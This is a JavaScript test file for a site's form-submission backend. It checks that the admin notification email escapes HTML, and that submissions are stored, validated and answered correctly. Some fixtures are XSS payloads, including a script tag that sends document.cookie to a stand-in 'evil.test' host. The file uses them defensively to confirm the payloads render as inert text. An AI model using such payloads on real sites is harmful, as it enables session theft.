// Security regression coverage: HTML injection fix in the admin
// form-submission notification email. Two layers:
//
// 1. buildFormNotificationEmail() (MAIL-01/02/03's professional template,
//    Backend/src/services/emailTemplates/formNotification.js) tested
//    directly with realistic malicious payloads -- this is the exact
//    function submitFormHandler calls to build the email body, not a
//    reimplementation of it. Pre-MAIL-01, this dumped raw escaped JSON
//    (`<pre>...</pre>`); these tests were updated to match the new
//    professional HTML structure while preserving the exact security
//    property under test -- escaping, no raw markup, Unicode preservation,
//    and non-mutation of the caller's values object.
// 2. submitFormHandler exercised end to end via the real Express app
//    (createApp()) against a throwaway in-memory MongoDB (mongodb-memory-
//    server, same pattern as blogPost.model.minimize.test.js and the auth
//    test suite) -- confirms the fix doesn't change the stored submission,
//    the HTTP response, or validation behavior. No SMTP is configured in
//    this test run, so sendMail() takes its existing, pre-proven
//    "log instead of sending" path (mailer.js) -- no real email is ever
//    sent, matching every other test in this codebase that touches
//    sendMail indirectly.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import { MongoMemoryServer } from 'mongodb-memory-server';
import mongoose from 'mongoose';

let mem;
let buildFormNotificationEmail;
let FormSubmissionModel;
let app;

before(async () => {
  mem = await MongoMemoryServer.create();
  await mongoose.connect(mem.getUri());
  ({ buildFormNotificationEmail } = await import('../../services/emailTemplates/formNotification.js'));
  ({ FormSubmissionModel } = await import('./formSubmission.model.js'));
  const { createApp } = await import('../../app.js');
  app = createApp();
});

after(async () => {
  await mongoose.disconnect();
  await mem.stop();
});

// --- buildFormNotificationEmail: the actual email-generation code path ---

test('normal submitted text renders correctly in the email body (HTML and plain-text)', () => {
  const { html, text } = buildFormNotificationEmail('contact', { name: 'Jane Doe', email: 'jane@example.test', message: 'Hello, I have a question.' });
  assert.match(html, /Jane Doe/);
  assert.match(html, /Hello, I have a question\./);
  assert.match(text, /Jane Doe/);
  assert.match(text, /Hello, I have a question\./);
});

test('no raw JSON is ever rendered (MAIL-01)', () => {
  const { html } = buildFormNotificationEmail('contact', { name: 'Jane Doe', email: 'jane@example.test', message: 'Hi' });
  assert.doesNotMatch(html, /<pre>/);
  assert.doesNotMatch(html, /\{\s*"name"/);
});

test('an HTML tag in a submitted field is escaped, not rendered as markup', () => {
  const { html } = buildFormNotificationEmail('contact', { name: 'A', email: 'a@example.test', message: '<b>bold claim</b>' });
  assert.doesNotMatch(html, /<b>bold claim<\/b>/);
  assert.match(html, /&lt;b&gt;bold claim&lt;\/b&gt;/);
});

test('script-like markup in a submitted field is displayed as inert text', () => {
  const { html } = buildFormNotificationEmail('contact', {
    name: 'A',
    email: 'a@example.test',
    message: '<script>fetch("https://evil.test/steal?c="+document.cookie)</script>',
  });
  assert.doesNotMatch(html, /<script>/);
  assert.match(html, /&lt;script&gt;/);
});

test('ampersands and quotation marks in submitted fields are escaped', () => {
  const { html } = buildFormNotificationEmail('contact', {
    name: 'A',
    email: 'a@example.test',
    organization: 'Smith & Co.',
    message: `They said "urgent" and it's real`,
  });
  assert.match(html, /Smith &amp; Co\./);
  assert.match(html, /&quot;urgent&quot;/);
  assert.match(html, /it&#39;s real/);
});

test('a multiline message is escaped and rendered with line breaks, not raw newlines or markup', () => {
  const { html, text } = buildFormNotificationEmail('contact', {
    name: 'A',
    email: 'a@example.test',
    message: 'Line one\n<script>bad()</script>\nLine three',
  });
  assert.match(html, /Line one<br>/);
  assert.match(html, /&lt;script&gt;bad\(\)&lt;\/script&gt;<br>/);
  assert.match(html, /Line three/);
  assert.match(text, /Line one/);
  assert.match(text, /Line three/);
});

test('Unicode and Sanskrit text in submitted fields is preserved exactly, unescaped', () => {
  const { html } = buildFormNotificationEmail('contact', { name: 'योगाचार्य', email: 'a@example.test', message: 'Namaste. Interested in the Gītā study group.' });
  assert.match(html, /योगाचार्य/);
  assert.match(html, /Gītā/);
});

test('building the email does not mutate the original submitted values object', () => {
  const values = { name: 'A', email: 'a@example.test', message: '<script>bad()</script>' };
  const beforeSnapshot = JSON.parse(JSON.stringify(values));
  buildFormNotificationEmail('contact', values);
  assert.deepEqual(values, beforeSnapshot, 'the values object passed in must be byte-identical afterward');
});

test('an optional/missing field (e.g. no organization) is simply omitted, not shown as blank or "undefined"', () => {
  const { html, text } = buildFormNotificationEmail('contact', { name: 'A', email: 'a@example.test', message: 'Hi' });
  assert.doesNotMatch(html, />undefined</);
  assert.doesNotMatch(html, />Organization</); // label itself must not appear when the field is absent
  assert.doesNotMatch(text, /undefined/);
});

test('every real formKey gets its own distinct, non-generic subject line (MAIL-03)', () => {
  const contact = buildFormNotificationEmail('contact', { name: 'A', email: 'a@example.test', message: 'hi' });
  const internship = buildFormNotificationEmail('contact', { name: 'A', email: 'a@example.test', message: 'hi', subject: 'Internships - Content Team' });
  const volunteer = buildFormNotificationEmail('contact', { name: 'A', email: 'a@example.test', message: 'hi', subject: 'Volunteering' });
  const csr = buildFormNotificationEmail('csr-enquiry', { name: 'A', email: 'a@example.test', message: 'hi', organisation: 'Org', mobile: '+911234567890' });
  const newsletter = buildFormNotificationEmail('newsletter', { email: 'a@example.test' });

  assert.equal(contact.subject, 'New Contact Enquiry – Vyoma.org');
  assert.equal(internship.subject, 'New Internship Application – Vyoma.org');
  assert.equal(volunteer.subject, 'New Volunteer Application – Vyoma.org');
  assert.equal(csr.subject, 'New CSR Partnership Enquiry – Vyoma.org');
  assert.equal(newsletter.subject, 'New Newsletter Subscription – Vyoma.org');

  const subjects = new Set([contact.subject, internship.subject, volunteer.subject, csr.subject, newsletter.subject]);
  assert.equal(subjects.size, 5, 'every form must have a distinct subject, not the same generic one');
});

test('an unrecognized formKey still gets a professional (never raw-JSON) fallback template', () => {
  const { subject, html } = buildFormNotificationEmail('some-future-form', { name: 'A', customField: 'value' });
  assert.match(subject, /Some Future Form/);
  assert.doesNotMatch(html, /<pre>/);
  assert.match(html, /Custom Field/); // prettified label, not the raw camelCase key
  assert.match(html, />value</);
});

test('an unrecognized contact subject/reason still falls back to the general enquiry template, never an error', () => {
  const { subject, heading } = (() => {
    const r = buildFormNotificationEmail('contact', { name: 'A', email: 'a@example.test', message: 'hi', reason: 'Something brand new' });
    return { subject: r.subject, heading: r.html };
  })();
  assert.equal(subject, 'New Contact Enquiry – Vyoma.org');
  assert.match(heading, /New contact enquiry/);
});

// --- submitFormHandler end to end: the fix must not change observable behavior ---

async function submit(formKey, values) {
  const server = await new Promise((resolve) => {
    const s = app.listen(0, () => resolve(s));
  });
  const { port } = server.address();
  try {
    const res = await fetch(`http://127.0.0.1:${port}/api/v1/forms/${formKey}/submissions`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ values, consent: true, sourceUrl: '/contact' }),
    });
    return { res, body: await res.json() };
  } finally {
    server.close();
  }
}

test('a submission containing HTML/script-like content still succeeds (201) and is stored unescaped in MongoDB', async () => {
  const values = {
    name: 'Attack Vector',
    email: 'attacker@example.test',
    message: '<script>alert(document.cookie)</script> and some normal text too',
  };
  const { res, body } = await submit('contact', values);
  assert.equal(res.status, 201);
  assert.ok(body.data.submissionId);

  const stored = await FormSubmissionModel.findById(body.data.submissionId).lean();
  assert.equal(
    stored.values.message,
    '<script>alert(document.cookie)</script> and some normal text too',
    'the stored submission must keep the raw, unescaped original text -- only the notification EMAIL is escaped'
  );
});

test('a normal, benign submission is unaffected by the fix', async () => {
  const { res, body } = await submit('contact', { name: 'Normal Person', email: 'normal@example.test', message: 'Just saying hello.' });
  assert.equal(res.status, 201);
  assert.ok(body.data.submissionId);
});

test('validation behavior (missing required fields) is unchanged by the fix', async () => {
  const { res, body } = await submit('contact', { email: 'no-name-or-message@example.test' });
  assert.equal(res.status, 422);
  assert.equal(body.code, 'VALIDATION_ERROR');
  assert.ok(body.fieldErrors.name);
  assert.ok(body.fieldErrors.message);
});

// --- Bug 1 investigation (reported: "Contact Form and Partner Enquiry forms
// are not submitting") -- the 'csr-enquiry' formKey (CSRProjectsBoard.jsx's
// "Partner Enquiry" form) had never been exercised end to end against the
// real app before; only 'contact' was. This submits the exact field shape
// that component actually sends (CSRProjectsBoard.jsx: name, email,
// organisation, mobile, comment mapped to message, projectOfInterest), to
// directly rule out (or confirm) a backend-side defect specific to this
// formKey or its extra, non-'contact' fields. ---

test('a "csr-enquiry" submission, with the exact field shape CSRProjectsBoard.jsx sends, succeeds (201) and stores every field including the extra ones', async () => {
  const values = {
    name: 'Partner Org Contact',
    email: 'partner@example.test',
    organisation: 'Example Foundation',
    mobile: '+91 98765 43210',
    message: 'Interested in partnering on the Experience Center.',
    projectOfInterest: 'SSS Experience Center – Vyoma HQ',
  };
  const { res, body } = await submit('csr-enquiry', values);
  assert.equal(res.status, 201);
  assert.ok(body.data.submissionId);

  const stored = await FormSubmissionModel.findById(body.data.submissionId).lean();
  assert.equal(stored.formKey, 'csr-enquiry');
  assert.equal(stored.values.organisation, 'Example Foundation');
  assert.equal(stored.values.mobile, '+91 98765 43210');
  assert.equal(stored.values.projectOfInterest, 'SSS Experience Center – Vyoma HQ');
});

test('a "csr-enquiry" submission missing the required message field is rejected with 422, same validation as every other formKey', async () => {
  const { res, body } = await submit('csr-enquiry', {
    name: 'Partner Org Contact',
    email: 'partner@example.test',
    organisation: 'Example Foundation',
    mobile: '+91 98765 43210',
    projectOfInterest: 'SSS Experience Center – Vyoma HQ',
  });
  assert.equal(res.status, 422);
  assert.equal(body.code, 'VALIDATION_ERROR');
  assert.ok(body.fieldErrors.message);
});
